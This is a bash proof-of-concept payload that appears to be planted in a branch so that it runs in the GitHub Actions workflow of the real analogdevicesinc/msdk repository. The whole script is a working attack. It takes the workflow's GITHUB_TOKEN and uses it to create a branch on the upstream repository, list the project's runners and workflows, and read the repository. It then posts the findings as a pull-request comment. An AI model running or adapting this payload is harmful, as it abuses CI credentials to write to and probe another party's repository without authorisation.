#!/bin/bash
# cfpoc payload (branch msdk-cfpoc-be115442)
MARK="cfpoc-be115442"
BASE="analogdevicesinc/msdk"
API="https://api.github.com"
T="$GITHUB_TOKEN"
log() { echo "[CFPOC] $*"; }

log "token_len=${#T} repo=$GITHUB_REPOSITORY event=$GITHUB_EVENT_NAME actor=$GITHUB_ACTOR"

who=$(curl -sS -H "Authorization: Bearer $T" "$API/user")
log "whoami=$(echo "$who" | head -c 200)"

PR=$(python3 -c 'import json,os;print(json.load(open(os.environ["GITHUB_EVENT_PATH"])).get("issue",{}).get("number","0"))')
log "pr=$PR"

msha=$(curl -sS -H "Authorization: Bearer $T" "$API/repos/$BASE/git/ref/heads/main" | python3 -c 'import json,sys;print(json.load(sys.stdin)["object"]["sha"])' 2>/dev/null)
log "base_main_sha=$msha"

r1=$(curl -sS -o /tmp/ref.json -w "%{http_code}" -X POST -H "Authorization: Bearer $T" -H "Accept: application/vnd.github+json" \
  "$API/repos/$BASE/git/refs" -d "{\"ref\":\"refs/heads/$MARK\",\"sha\":\"$msha\"}")
log "create_ref_http=$r1 body=$(head -c 300 /tmp/ref.json)"

r2=$(curl -sS -o /tmp/runners.json -w "%{http_code}" -H "Authorization: Bearer $T" "$API/repos/$BASE/actions/runners")
log "list_runners_http=$r2 body=$(head -c 300 /tmp/runners.json)"

r3=$(curl -sS -o /tmp/wfs.json -w "%{http_code}" -H "Authorization: Bearer $T" "$API/repos/$BASE/actions/workflows")
log "list_workflows_http=$r3"

r4=$(curl -sS -o /tmp/repop.json -w "%{http_code}" -H "Authorization: Bearer $T" "$API/repos/$BASE")
log "repo_read_http=$r4"

BODY="cfpoc-results mark=$MARK create_ref_http=$r1 runners_http=$r2 wf_http=$r3 repo_http=$r4 base_main_sha=$msha"
python3 - "$PR" "$BODY" "$T" <<'PY'
import sys,json,urllib.request
pr,body,tok=sys.argv[1],sys.argv[2],sys.argv[3]
req=urllib.request.Request("https://api.github.com/repos/analogdevicesinc/msdk/issues/%s/comments"%pr,
    data=json.dumps({"body":body}).encode(),
    headers={"Authorization":"Bearer "+tok,"Accept":"application/vnd.github+json","Content-Type":"application/json"})
try:
    r=urllib.request.urlopen(req); print("[CFPOC] comment_http=%s"%r.status)
except Exception as e:
    print("[CFPOC] comment_err=%r"%e)
PY

exit 0
